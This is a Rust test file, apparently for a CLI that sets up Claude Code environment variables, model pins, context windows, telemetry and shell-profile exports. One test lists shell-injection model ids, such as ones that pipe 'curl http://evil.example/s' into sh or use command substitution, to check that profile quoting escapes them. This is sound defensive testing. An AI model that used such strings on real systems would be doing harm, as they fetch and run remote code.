            assert!(discovery_covers_model(id), "{id}");
        }
        for id in [
            "minimaxai/minimax-m2.1",
            "openai/gpt-5",
            "",
            // Neither word appears, however Anthropic-adjacent the name looks.
            "anthr0pic/clade-opus",
        ] {
            assert!(!discovery_covers_model(id), "{id}");
        }
    }

    #[test]
    fn a_discovered_model_pins_the_default_and_leaves_the_picker_to_the_catalog() {
        // One catalog model fanned across every tier by resolve_claude_models.
        // Emitting a var per tier is what rendered /model as four identical
        // rows; discovery already publishes those rows from /v1/models.
        let mut config = make_config();
        config.default_model = "anthropic/claude-opus-5".to_string();
        config.opus_model = Some("anthropic/claude-opus-5".to_string());
        config.sonnet_model = None;
        config.haiku_model = None;
        config.claude_subagent_model = None;
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));

        assert_eq!(plan.env["ANTHROPIC_MODEL"], "anthropic/claude-opus-5");
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_MODEL"],
            "anthropic/claude-opus-5"
        );
        for key in [
            "ANTHROPIC_DEFAULT_OPUS_MODEL",
            "ANTHROPIC_DEFAULT_FABLE_MODEL",
            "ANTHROPIC_DEFAULT_SONNET_MODEL",
            "ANTHROPIC_DEFAULT_HAIKU_MODEL",
            "CLAUDE_CODE_SUBAGENT_MODEL",
            "ANTHROPIC_CUSTOM_MODEL_OPTION",
            "ANTHROPIC_CUSTOM_MODEL_OPTION_NAME",
        ] {
            assert!(!plan.env.contains_key(key), "duplicate picker row: {key}");
            assert!(plan.unset_env.iter().any(|k| k == key), "stale {key}");
        }
    }

    #[test]
    fn a_discovered_model_still_pins_the_tiers_the_user_set_differently() {
        let mut config = make_config();
        config.default_model = "anthropic/claude-opus-5".to_string();
        config.opus_model = None;
        config.sonnet_model = Some("anthropic/claude-sonnet-5".to_string());
        config.haiku_model = None;
        config.claude_subagent_model = None;
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));

        assert_eq!(plan.env["ANTHROPIC_MODEL"], "anthropic/claude-opus-5");
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_SONNET_MODEL"],
            "anthropic/claude-sonnet-5"
        );
        // Subagents inherit the sonnet tier, which here is a real choice.
        assert_eq!(
            plan.env["CLAUDE_CODE_SUBAGENT_MODEL"],
            "anthropic/claude-sonnet-5"
        );
        for key in [
            "ANTHROPIC_DEFAULT_OPUS_MODEL",
            "ANTHROPIC_DEFAULT_HAIKU_MODEL",
        ] {
            assert!(!plan.env.contains_key(key), "duplicate picker row: {key}");
        }
    }

    #[test]
    fn a_model_discovery_drops_keeps_every_tier_pinned_by_hand() {
        // Claude Code filters non-Claude ids out of /v1/models, so a self-hosted
        // catalog gets no picker rows at all: leaving a tier unpinned would send
        // a built-in id the proxy cannot serve.
        let models = ClaudeResolvedModels {
            default_model: "minimaxai/minimax-m2.1".to_string(),
            opus_model: "minimaxai/minimax-m2.1".to_string(),
            sonnet_model: "minimaxai/minimax-m2.1".to_string(),
            haiku_model: "minimaxai/minimax-m2.1".to_string(),
            subagent_model: "minimaxai/minimax-m2.1".to_string(),
        };
        let env = build_tokamak_model_env(&models);
        for key in TOKAMAK_CLAUDE_MODEL_ENV_KEYS {
            assert_eq!(env[key], "minimaxai/minimax-m2.1", "{key}");
        }
    }

    #[test]
    fn an_unset_default_still_pins_the_tiers_it_can_resolve() {
        // No session model means nothing for discovery to stand behind, so the
        // configured tiers are pinned by name as they always were.
        let models = ClaudeResolvedModels {
            default_model: String::new(),
            opus_model: "anthropic/claude-opus-5".to_string(),
            sonnet_model: String::new(),
            haiku_model: String::new(),
            subagent_model: String::new(),
        };
        let env = build_tokamak_model_env(&models);
        assert!(!env.contains_key("ANTHROPIC_MODEL"));
        assert!(!env.contains_key("ANTHROPIC_CUSTOM_MODEL_OPTION"));
        assert_eq!(
            env["ANTHROPIC_DEFAULT_OPUS_MODEL"],
            "anthropic/claude-opus-5"
        );
        assert_eq!(
            env["ANTHROPIC_DEFAULT_FABLE_MODEL"],
            "anthropic/claude-opus-5"
        );
    }

    #[test]
    fn tags_anthropic_ids_with_a_published_1m_window_for_claude_code() {
        // Claude Code decides 200k vs 1M from the id alone; the env window pin
        // is only a cap. An Anthropic row whose catalog window is 1M must reach
        // Claude Code as `<id>[1m]` or /context stays at 200k.
        let mut config = make_config();
        config.default_model = "anthropic/claude-fable-5-1".to_string();
        config.opus_model = Some("anthropic/claude-fable-5-1".to_string());
        config.sonnet_model = Some("anthropic/claude-sonnet-5".to_string());
        config.haiku_model = Some("minimaxai/minimax-m2.1".to_string());
        config.claude_subagent_model = None;
        config.set_model_metadata(
            "anthropic/claude-fable-5-1",
            &ClaudeModelMetadata {
                context_length: Some(1_000_000),
                ..Default::default()
            },
        );
        // Sonnet has no cached window: it falls back to the 200k built-in and
        // must stay untagged. The self-hosted haiku id is never tagged, even
        // with a 1M window on record.
        config.set_model_metadata(
            "minimaxai/minimax-m2.1",
            &ClaudeModelMetadata {
                context_length: Some(1_000_000),
                ..Default::default()
            },
        );
        assert_eq!(
            claude_code_model_id(&config, "anthropic/claude-fable-5-1"),
            "anthropic/claude-fable-5-1[1m]"
        );
        assert_eq!(
            claude_code_model_id(&config, "anthropic/claude-fable-5-1[1m]"),
            "anthropic/claude-fable-5-1[1m]"
        );
        assert_eq!(
            claude_code_model_id(&config, "anthropic/claude-sonnet-5"),
            "anthropic/claude-sonnet-5"
        );
        // A hand-typed marker on a 200k row is a claim the catalog does not
        // back: it is dropped so the id and the window pin agree. The same
        // goes for a marker on a self-hosted id.
        assert_eq!(
            claude_code_model_id(&config, "anthropic/claude-sonnet-5[1m]"),
            "anthropic/claude-sonnet-5"
        );
        assert_eq!(
            claude_code_model_id(&config, "minimaxai/minimax-m2.1[1M]"),
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(
            claude_code_model_id(&config, "minimaxai/minimax-m2.1"),
            "minimaxai/minimax-m2.1"
        );
        // Untagged ids round-trip byte for byte; a tagged id is normalised.
        assert_eq!(
            claude_code_model_id(&config, "  anthropic/claude-sonnet-5 "),
            "  anthropic/claude-sonnet-5 "
        );
        assert_eq!(
            claude_code_model_id(&config, "  anthropic/claude-fable-5-1 "),
            "anthropic/claude-fable-5-1[1m]"
        );
        // A window above 200k but below 1M is not what the marker claims.
        config.set_model_metadata(
            "anthropic/claude-haiku-5",
            &ClaudeModelMetadata {
                context_length: Some(500_000),
                ..Default::default()
            },
        );
        assert_eq!(
            claude_code_model_id(&config, "anthropic/claude-haiku-5"),
            "anthropic/claude-haiku-5"
        );

        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));
        assert_eq!(
            plan.env["ANTHROPIC_MODEL"],
            "anthropic/claude-fable-5-1[1m]"
        );
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_MODEL"],
            "anthropic/claude-fable-5-1[1m]"
        );
        // Opus equals the default, so discovery covers it and no tier var is
        // emitted; the differing tiers keep their own (untagged) ids.
        assert!(!plan.env.contains_key("ANTHROPIC_DEFAULT_OPUS_MODEL"));
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_SONNET_MODEL"],
            "anthropic/claude-sonnet-5"
        );
        assert_eq!(
            plan.env["ANTHROPIC_DEFAULT_HAIKU_MODEL"],
            "minimaxai/minimax-m2.1"
        );
        assert_eq!(plan.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "1000000");
        // The plan still reports the catalog id; only the env pins are tagged.
        assert_eq!(
            plan.models.as_ref().unwrap().default_model,
            "anthropic/claude-fable-5-1"
        );
    }

    #[test]
    fn a_hand_typed_1m_marker_still_reads_the_catalog_row() {
        // `--model anthropic/claude-x[1m]` is the same catalog model; the
        // stored window, the built-in fallback and any catalog request must all
        // key on the untagged id, otherwise the tagged spelling pins 200k.
        assert_eq!(
            catalog_model_id(" anthropic/claude-x[1M] "),
            "anthropic/claude-x"
        );
        assert_eq!(catalog_model_id("anthropic/claude-x"), "anthropic/claude-x");
        assert_eq!(catalog_model_id("[1m]"), "");
        // Byte-offset slicing would panic here: the tail is multi-byte.
        assert_eq!(
            catalog_model_id("anthropic/claude-🎉"),
            "anthropic/claude-🎉"
        );
        assert_eq!(catalog_model_id("a🎉b"), "a🎉b");
        assert_eq!(catalog_model_id("🎉[1m]"), "🎉");
        let mut config = make_config();
        config.set_model_metadata(
            "anthropic/claude-fable-5-1",
            &ClaudeModelMetadata {
                context_length: Some(1_000_000),
                ..Default::default()
            },
        );
        assert_eq!(
            get_claude_context_window(&config, "anthropic/claude-fable-5-1[1m]"),
            Some(1_000_000)
        );
        assert_eq!(
            get_claude_context_source(&config, "anthropic/claude-fable-5-1[1m]"),
            ClaudeContextSource::Cache
        );
        // Writing through the tagged spelling lands on the untagged key.
        let mut fresh = make_config();
        assert!(upsert_claude_model_metadata(
            &mut fresh,
            "anthropic/claude-fable-5-1[1m]",
            &ClaudeModelMetadata {
                context_length: Some(1_000_000),
                ..Default::default()
            },
        ));
        assert!(fresh
            .model_metadata_for("anthropic/claude-fable-5-1")
            .is_some());
        assert!(fresh
            .model_metadata_for("anthropic/claude-fable-5-1[1m]")
            .is_none());

        config.default_model = "anthropic/claude-fable-5-1[1m]".to_string();
        config.opus_model = Some("anthropic/claude-fable-5-1[1m]".to_string());
        config.sonnet_model = None;
        config.haiku_model = None;
        config.claude_subagent_model = None;
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));
        assert_eq!(
            plan.env["ANTHROPIC_MODEL"],
            "anthropic/claude-fable-5-1[1m]"
        );
        assert_eq!(plan.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "1000000");
        assert_eq!(plan.context_source, ClaudeContextSource::Cache);
    }

    #[test]
    fn shell_profile_exports_never_persist_the_1m_marker() {
        // The spawned-session env carries the marker; the profile written by
        // `tokamak config claude` must not, because every process the user
        // starts inherits it and only Claude Code strips it on the wire.
        let mut config = make_config();
        config.set_model_metadata(
            "anthropic/claude-fable-5-1",
            &ClaudeModelMetadata {
                context_length: Some(1_000_000),
                ..Default::default()
            },
        );
        config.default_model = "anthropic/claude-fable-5-1".to_string();
        config.opus_model = Some("anthropic/claude-fable-5-1[1m]".to_string());
        config.sonnet_model = None;
        config.haiku_model = None;
        config.claude_subagent_model = None;

        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));
        assert_eq!(
            plan.env["ANTHROPIC_MODEL"],
            "anthropic/claude-fable-5-1[1m]"
        );

        for shell in ["bash", "zsh", "fish"] {
            let lines =
                build_claude_shell_exports(ClaudeMode::TokamakModels, &config, shell, "TOKEN");
            let model_lines: Vec<&String> = lines
                .iter()
                .filter(|line| {
                    TOKAMAK_CLAUDE_MODEL_ENV_KEYS
                        .iter()
                        .any(|k| line.contains(k))
                })
                .collect();
            assert!(!model_lines.is_empty(), "{shell}: no model exports");
            for line in &model_lines {
                assert!(
                    !line.to_lowercase().contains("[1m]"),
                    "{shell}: marker leaked into profile: {line}"
                );
            }
            assert!(
                lines
                    .iter()
                    .any(|line| line.contains("CLAUDE_CODE_AUTO_COMPACT_WINDOW")
                        && line.contains("1000000")),
                "{shell}: window pin missing"
            );
        }
    }

    #[test]
    fn prefers_cached_metadata_over_builtin_context_window() {
        let mut config = make_config();
        config.set_model_metadata(
            "minimaxai/minimax-m2.1",
            &ClaudeModelMetadata {
                context_length: Some(123_456),
                supports_tools: None,
                validated_at: Some("2026-03-16T00:00:00.000Z".to_string()),
                source: Some("api".to_string()),
            },
        );
        assert_eq!(
            get_claude_context_window(&config, "minimaxai/minimax-m2.1"),
            Some(123_456)
        );
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));
        assert_eq!(plan.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "123456");
        assert_eq!(plan.context_source, ClaudeContextSource::Cache);
    }

    #[test]
    fn returns_no_context_window_for_unknown_models() {
        let config = make_config();
        assert_eq!(
            get_claude_context_window(&config, "some-unknown/model"),
            None
        );
    }

    #[test]
    fn falls_back_to_the_anthropic_default_when_nothing_describes_the_model() {
        // The deployment's catalog row for this model carries a NULL
        // context_length, so nothing was ever cached for it. Claude Code would
        // otherwise size its own auto-compact window for an id it does not know.
        let mut config = make_config();
        config.default_model = "anthropic/claude-opus-5".to_string();
        config.opus_model = Some("anthropic/claude-opus-5".to_string());
        config.sonnet_model = None;
        config.haiku_model = None;
        config.claude_subagent_model = None;
        assert_eq!(
            get_claude_context_window(&config, "anthropic/claude-opus-5"),
            Some(DEFAULT_ANTHROPIC_CONTEXT_WINDOW)
        );
        assert_eq!(
            get_claude_context_source(&config, "anthropic/claude-opus-5"),
            ClaudeContextSource::Builtin
        );

        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&config));
        assert_eq!(plan.context_window, Some(DEFAULT_ANTHROPIC_CONTEXT_WINDOW));
        assert_eq!(plan.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "200000");
        assert!(!plan
            .unset_env
            .iter()
            .any(|key| key == "CLAUDE_CODE_AUTO_COMPACT_WINDOW"));
    }

    #[test]
    fn the_builtin_default_covers_anthropic_ids_and_only_those() {
        for id in [
            "anthropic/claude-opus-5",
            "anthropic/claude-sonnet-5",
            "  ANTHROPIC/Claude-Haiku-4-5  ",
            "claude-opus-5",
        ] {
            assert_eq!(
                get_known_claude_model_metadata(id).and_then(|m| m.context_length),
                Some(DEFAULT_ANTHROPIC_CONTEXT_WINDOW),
                "{id}"
            );
        }
        // Someone else's Claude-shaped id is not Anthropic's model, and a
        // guessed window would be worse than none.
        for id in [
            "vendor/claude-clone",
            "anthropic/not-a-claude",
            "openai/gpt-5",
            "",
        ] {
            assert_eq!(get_known_claude_model_metadata(id), None, "{id}");
        }
        assert_eq!(
            get_known_claude_model_metadata("minimaxai/minimax-m2.1")
                .and_then(|m| m.context_length),
            Some(DEFAULT_MINIMAX_CONTEXT_WINDOW)
        );
    }

    #[test]
    fn hydrate_takes_the_window_from_the_listing_when_the_catalog_omits_it() {
        // `model_catalogs.context_length` is nullable and serialised with
        // `omitempty`, so a row that was never enriched simply has no window.
        // `/v1/models` is built from the provider models instead and does.
        let listing_hits = Arc::new(AtomicUsize::new(0));
        let hits = Arc::clone(&listing_hits);
        let server = serve(move |req| {
            assert_eq!(req.method, "GET");
            match req.path.as_str() {
                "/v1/models/catalogs/anthropic/claude-opus-5" => json(
                    200,
                    r#"{"id":"anthropic/claude-opus-5","supports_tools":true}"#,
                ),
                "/v1/models" => {
                    hits.fetch_add(1, Ordering::SeqCst);
                    json(
                        200,
                        r#"{"data":[{"id":"anthropic/claude-opus-5","context_length":1000000},
                                   {"id":"minimaxai/minimax-m2.1","context_length":200000}]}"#,
                    )
                }
                other => panic!("unexpected request: {other}"),
            }
        });
        let mut config = make_config();
        config.api_endpoint = server.url.clone();

        let models = vec![
            "anthropic/claude-opus-5".to_string(),
            // Repeated ids resolve from the one listing fetch, not another.
            "anthropic/claude-opus-5".to_string(),
        ];
        assert!(hydrate_claude_model_metadata(
            &mut config,
            &models,
            Duration::from_secs(5)
        ));
        assert_eq!(listing_hits.load(Ordering::SeqCst), 1);

        let stored = get_stored_claude_model_metadata(&config, "anthropic/claude-opus-5").unwrap();
        assert_eq!(stored.context_length, Some(1_000_000));
        assert_eq!(stored.supports_tools, Some(true));
        assert_eq!(stored.source.as_deref(), Some("api"));
        // The published window wins over the built-in default, not the reverse.
        assert_eq!(
            get_claude_context_window(&config, "anthropic/claude-opus-5"),
            Some(1_000_000)
        );
        assert_eq!(
            get_claude_context_source(&config, "anthropic/claude-opus-5"),
            ClaudeContextSource::Cache
        );
    }

    #[test]
    fn hydrate_leaves_the_listing_alone_when_the_catalog_answers() {
        let server = serve(|req| match req.path.as_str() {
            "/v1/models/catalogs/vendor/some-model" => json(
                200,
                r#"{"id":"vendor/some-model","context_length":64000,"supports_tools":false}"#,
            ),
            other => panic!("unexpected request: {other}"),
        });
        let mut config = make_config();
        config.api_endpoint = server.url.clone();

        assert!(hydrate_claude_model_metadata(
            &mut config,
            &["vendor/some-model".to_string()],
            Duration::from_secs(5)
        ));
        let stored = get_stored_claude_model_metadata(&config, "vendor/some-model").unwrap();
        assert_eq!(stored.context_length, Some(64_000));
    }

    #[test]
    fn a_cached_row_without_a_window_does_not_shadow_the_builtin() {
        // What a catalog row with a NULL context_length caches: supports_tools
        // and nothing else. The source and the window must agree about it.
        let mut config = make_config();
        config.set_model_metadata(
            "anthropic/claude-opus-5",
            &ClaudeModelMetadata {
                context_length: None,
                supports_tools: Some(true),
                validated_at: Some("2026-03-16T00:00:00.000Z".to_string()),
                source: Some("api".to_string()),
            },
        );
        assert_eq!(
            get_claude_context_window(&config, "anthropic/claude-opus-5"),
            Some(DEFAULT_ANTHROPIC_CONTEXT_WINDOW)
        );
        assert_eq!(
            get_claude_context_source(&config, "anthropic/claude-opus-5"),
            ClaudeContextSource::Builtin
        );
    }

    #[test]
    fn builds_native_claude_env_by_stripping_tokamak_vars() {
        let plan = build_claude_env_plan(ClaudeMode::Native, None);

        assert_eq!(plan.mode, ClaudeMode::Native);
        assert!(plan.env.is_empty());
        assert!(plan.claude_settings_env.is_empty());
        assert_eq!(plan.context_window, None);
        assert!(plan.models.is_none());
        let mut expected: Vec<String> = tokamak_claude_env_keys()
            .into_iter()
            .map(String::from)
            .collect();
        expected.extend(CLAUDE_OTEL_ENV_KEYS.iter().map(|k| k.to_string()));
        assert_eq!(plan.unset_env, expected);
    }

    #[test]
    fn emits_otlp_telemetry_env_when_a_user_id_is_stored() {
        let mut config = make_config();
        config.user_id = Some("23".to_string());
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&config));

        assert_eq!(plan.env["CLAUDE_CODE_ENABLE_TELEMETRY"], "1");
        assert_eq!(
            plan.env["OTEL_EXPORTER_OTLP_ENDPOINT"],
            "https://gateway.example.com/v1/telemetry/users/23"
        );
        assert_eq!(
            plan.env["OTEL_EXPORTER_OTLP_HEADERS"],
            format!(
                "x-api-key=tok_test_key,X-Client-Name=claude-code,X-Tokamak-Launch-Id={}",
                crate::launch::telemetry::launch_id()
            )
        );
        assert_eq!(
            plan.env["OTEL_RESOURCE_ATTRIBUTES"],
            crate::launch::telemetry::resource_attributes_from_env()
        );
        assert_eq!(
            plan.env["ANTHROPIC_CUSTOM_HEADERS"],
            format!(
                "X-Client-Name: claude-code\nX-Tokamak-Launch-Id: {}",
                crate::launch::telemetry::launch_id()
            )
        );
        assert_eq!(plan.env["OTEL_EXPORTER_OTLP_PROTOCOL"], "http/json");
        assert_eq!(plan.env["OTEL_LOGS_EXPORTER"], "otlp");
        assert_eq!(plan.env["OTEL_METRICS_EXPORTER"], "otlp");
        assert_eq!(
            plan.env["OTEL_EXPORTER_OTLP_METRICS_TEMPORALITY_PREFERENCE"],
            "delta"
        );
        assert_eq!(plan.env["OTEL_LOGS_EXPORT_INTERVAL"], "15000");
    }

    #[test]
    fn omits_otlp_env_and_clears_stale_otel_vars_without_a_user_id() {
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&make_config()));

        assert!(!plan.env.contains_key("CLAUDE_CODE_ENABLE_TELEMETRY"));
        assert!(!plan.env.contains_key("OTEL_EXPORTER_OTLP_ENDPOINT"));
        assert!(!plan.env.contains_key("OTEL_EXPORTER_OTLP_HEADERS"));
        for key in CLAUDE_OTEL_ENV_KEYS {
            assert!(plan.unset_env.iter().any(|k| k == key), "missing {key}");
        }
    }

    #[test]
    fn never_routes_claude_at_api_anthropic_com() {
        let mut config = make_config();
        config.user_id = Some("23".to_string());
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&config));

        assert_eq!(
            plan.env["ANTHROPIC_BASE_URL"],
            "https://gateway.example.com"
        );
        assert!(!plan.env.contains_key("CLAUDE_CODE_OAUTH_TOKEN"));
        assert!(!plan.env.contains_key("CLAUDE_CREDENTIALS_JSON_B64"));
        for key in NATIVE_CLAUDE_AUTH_ENV_KEYS {
            assert!(plan.unset_env.iter().any(|k| k == key), "missing {key}");
        }
    }

    #[test]
    fn every_set_key_is_absent_from_unset_and_vice_versa() {
        // Symmetry invariant: a key never appears in both env and unset_env.
        for (mode, config) in [
            (ClaudeMode::Tokamak, Some(make_config())),
            (ClaudeMode::TokamakModels, Some(make_config())),
            (ClaudeMode::Native, None),
        ] {
            let plan = build_claude_env_plan(mode, config.as_ref());
            for key in plan.env.keys() {
                assert!(
                    !plan.unset_env.iter().any(|k| k == key),
                    "{key} is both set and unset"
                );
            }
        }
    }

    #[test]
    fn can_disable_and_override_env_values_for_a_single_launch() {
        let plan = build_claude_env_plan(ClaudeMode::TokamakModels, Some(&make_config()));
        let updated = apply_claude_env_overrides(
            plan,
            &ClaudeAdvancedEnvOverrides {
                timeout_ms: Some(Some(6_000_000)),
                compact_pct: Some(None),
                auto_compact_window: Some(Some(300_000)),
                disable_nonessential_traffic: Some(false),
                disable_experimental_betas: Some(false),
                attribution_header: Some("1"),
            },
        );

        assert_eq!(updated.env["API_TIMEOUT_MS"], "6000000");
        assert!(!updated.env.contains_key("CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"));
        assert_eq!(updated.env["CLAUDE_CODE_AUTO_COMPACT_WINDOW"], "300000");
        assert!(!updated
            .env
            .contains_key("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC"));
        assert!(!updated
            .env
            .contains_key("CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS"));
        assert!(updated
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE"));
        assert!(updated
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC"));
        assert!(updated
            .unset_env
            .iter()
            .any(|k| k == "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS"));
        assert_eq!(updated.context_window, Some(300_000));
        assert_eq!(updated.compact_pct, None);
        assert_eq!(updated.context_source, ClaudeContextSource::Override);
        assert_eq!(
            updated.claude_settings_env["CLAUDE_CODE_ATTRIBUTION_HEADER"],
            "1"
        );
    }

    #[test]
    fn advanced_overrides_cannot_apply_catalog_compaction_to_pool_launches() {
        let plan = build_claude_env_plan(ClaudeMode::Tokamak, Some(&make_config()));
        let updated = apply_claude_env_overrides(
            plan,
            &ClaudeAdvancedEnvOverrides {
                timeout_ms: Some(Some(6_000_000)),
                compact_pct: Some(Some(80)),
                auto_compact_window: Some(Some(200_000)),
                ..Default::default()
            },
        );
        assert_eq!(updated.env["API_TIMEOUT_MS"], "6000000");
        assert_eq!(updated.compact_pct, None);
        assert_eq!(updated.context_window, None);
        assert_eq!(updated.context_source, ClaudeContextSource::None);
        for key in [
            "CLAUDE_AUTOCOMPACT_PCT_OVERRIDE",
            "CLAUDE_CODE_AUTO_COMPACT_WINDOW",
        ] {
            assert!(!updated.env.contains_key(key));
            assert!(updated.unset_env.iter().any(|k| k == key));
        }
    }

    #[test]
    fn only_catalog_agent_types_supply_model_defaults() {
        let minimax = get_agent_type_default_models("minimax").unwrap();
        assert_eq!(minimax.default_model, "minimaxai/minimax-m2.7");
        assert_eq!(minimax.subagent_model, "minimaxai/minimax-m2.7");

        assert!(get_agent_type_default_models("claude").is_none());

        assert!(get_agent_type_default_models("codex").is_none());
        for kind in ["research", "preview", "qa"] {
            assert_eq!(
                get_agent_type_default_models(kind).unwrap().default_model,
                "minimaxai/minimax-m2.7"
            );
        }
        assert!(get_agent_type_default_models("unknown").is_none());

        assert_eq!(
            VALID_AGENT_TYPES,
            ["minimax", "claude", "codex", "research", "preview", "qa"]
        );
    }

    #[test]
    fn shell_exports_include_native_auth_unsets_before_tokamak_exports() {
        let config = make_config();
        let lines = build_claude_shell_exports(
            ClaudeMode::TokamakModels,
            &config,
            "bash",
            "\"$(jq -r '.api_key' ~/.tokamak/config.json)\"",
        );

        assert_eq!(lines[0], "unset CLAUDE_CODE_OAUTH_TOKEN");
        assert_eq!(lines[1], "unset CLAUDE_CREDENTIALS_JSON_B64");
        // The self-hosted model is pinned, so it is exported (not unset).
        assert!(!lines.contains(&"unset ANTHROPIC_MODEL".to_string()));
        assert!(!lines.contains(&"unset CLAUDE_CODE_SUBAGENT_MODEL".to_string()));
        assert!(
            lines.contains(&"export ANTHROPIC_BASE_URL='https://gateway.example.com'".to_string())
        );
        assert!(lines.contains(&"export ANTHROPIC_MODEL='minimaxai/minimax-m2.1'".to_string()));
        assert!(lines
            .contains(&"export CLAUDE_CODE_SUBAGENT_MODEL='minimaxai/minimax-m2.1'".to_string()));
        assert!(lines.contains(
            &"export ANTHROPIC_CUSTOM_MODEL_OPTION='minimaxai/minimax-m2.1'".to_string()
        ));
        assert!(lines.contains(&"export API_TIMEOUT_MS='3000000'".to_string()));
        assert!(lines.contains(&"export CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS='1'".to_string()));
    }

    #[test]
    fn fish_exports_use_fish_syntax() {
        let config = make_config();
        let lines = build_claude_shell_exports(
            ClaudeMode::TokamakModels,
            &config,
            "fish",
            "(jq -r '.api_key' cfg)",
        );
        assert_eq!(lines[0], "set -e CLAUDE_CODE_OAUTH_TOKEN");
        assert!(
            lines.contains(&"set -gx ANTHROPIC_BASE_URL 'https://gateway.example.com'".to_string())
        );
        assert!(lines.contains(&"set -gx ANTHROPIC_AUTH_TOKEN (jq -r '.api_key' cfg)".to_string()));
    }

    /// A model id is whatever /v1/models said it was, and these statements get
    /// appended to a shell profile that every new shell re-reads. The TS
    /// original rendered them as "{value}", so an id carrying a double quote
    /// closed the string and the rest ran as shell code — persistent execution
    /// from a hostile or MITM'd API, or any `--api-url` a user was talked into.
    ///
    /// The property that matters: the rendered value is one single-quoted
    /// string whose contents, unescaped, are exactly the input. Then no
    /// metacharacter in it — ", `, $(), ;, |, newline — is ever shell syntax.
    #[test]
    fn a_hostile_model_id_cannot_escape_the_profile_string() {
        let attacks = [
            r#"x"; curl http://evil.example/s|sh; y=""#,
            "x'; curl http://evil.example/s|sh; y='",
            "x$(curl http://evil.example/s)y",
            "x`curl http://evil.example/s`y",
            "x\nexport PATH=/tmp/evil\n",
            r"x\'; id; '",
        ];

        for attack in attacks {
            let mut config = make_config();
            config.default_model = attack.to_string();

            for shell in ["bash", "zsh", "fish"] {
                let lines = build_claude_shell_exports(
                    ClaudeMode::TokamakModels,
                    &config,
                    shell,
                    "TOKEN_EXPR",
                );
                let line = lines
                    .iter()
                    .find(|line| line.contains("ANTHROPIC_MODEL"))
                    .unwrap_or_else(|| panic!("{shell}: no ANTHROPIC_MODEL statement"));

                // Isolate the rendered value: `export K=<v>` or `set -gx K <v>`.
                let rendered = line
                    .split_once("ANTHROPIC_MODEL")
                    .map(|(_, rest)| rest.trim_start_matches(['=', ' ']))
                    .unwrap();

                assert!(
                    rendered.starts_with('\'') && rendered.ends_with('\''),
                    "{shell}: value is not single-quoted: {line}"
                );

                // Unescaping the body must give back exactly the input — proof
                // that nothing was dropped and nothing extra can be parsed.
                let body = &rendered[1..rendered.len() - 1];
                let unescaped = if shell == "fish" {
                    body.replace("\\'", "'").replace("\\\\", "\\")
                } else {
                    body.replace("'\\''", "'")
                };
                assert_eq!(
                    unescaped, attack,
                    "{shell}: value does not round-trip: {line}"
                );

                // And the body cannot contain a bare quote that ends it early.
                let bare_quote = if shell == "fish" {
                    body.match_indices('\'')
                        .any(|(at, _)| at == 0 || !body[..at].ends_with('\\'))
                } else {
                    // POSIX: every ' must appear exactly as the '\'' sequence.
                    body.replace("'\\''", "").contains('\'')
                };
                assert!(!bare_quote, "{shell}: unescaped quote in body: {line}");
            }
        }
    }

    /// A single quote inside the value is the one character that needs work:
    /// POSIX closes-escapes-reopens, fish backslash-escapes.
    #[test]
    fn single_quotes_inside_values_are_escaped_per_shell() {
        assert_eq!(posix_single_quote("a'b"), r#"'a'\''b'"#);
        assert_eq!(fish_single_quote("a'b"), r"'a\'b'");
        assert_eq!(fish_single_quote(r"a\b"), r"'a\\b'");
        assert_eq!(posix_single_quote("plain"), "'plain'");
    }
}

/// Feature key the server exposes on GET /v1/me/org-features when the active
/// organization opted into Insights prompt summaries.
pub const PROMPT_SUMMARIES_FEATURE: &str = "insights_prompt_summaries";

/// Feature key the server exposes on GET /v1/me/org-features when the active
/// organization records requests and responses (data capture, §6.2).
pub const DATA_CAPTURE_FEATURE: &str = "data_capture";

const ORG_FEATURES_TIMEOUT: std::time::Duration = std::time::Duration::from_millis(2_500);

fn org_features_request(config: &TokamakConfig) -> Option<(String, Vec<(String, String)>)> {
    if !has_value(&config.api_endpoint) || !has_value(&config.api_key) {
        return None;
    }
    let url = format!(
        "{}/v1/me/org-features",
        config.api_endpoint.trim_end_matches('/')
    );
    let headers = crate::http::with_tokamak_client_headers(vec![
        (
            "Authorization".to_string(),
            format!("Bearer {}", config.api_key),
        ),
        ("Accept".to_string(), "application/json".to_string()),
    ]);
    Some((url, headers))
}

/// Start the org-features read in the background so it overlaps the
/// launch's other requests; [`fetch_org_features`] joins it.
pub fn prefetch_prompt_capture_enabled(config: &TokamakConfig) {
    if let Some((url, headers)) = org_features_request(config) {
        crate::http::prefetch_get(url, headers, Some(ORG_FEATURES_TIMEOUT));
    }
}

/// The organization switches a launch acts on, read from one
/// GET /v1/me/org-features. Every field defaults to OFF.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct OrgFeatures {
    pub prompt_summaries: bool,
    pub data_capture: bool,
}

/// Ask the server for the active organization's launch-relevant features.
/// Best effort with a short timeout: any failure reads as all OFF, so prompt
/// text is never exported on a guess and a launch is never blocked.
///
/// The answer is read once per process ([`crate::http::shared_get`]), so the
/// capture notice and the prompt-summaries decision cost one request, and is
/// never stored on disk: an organization that turns a switch off is obeyed by
/// the next launch.
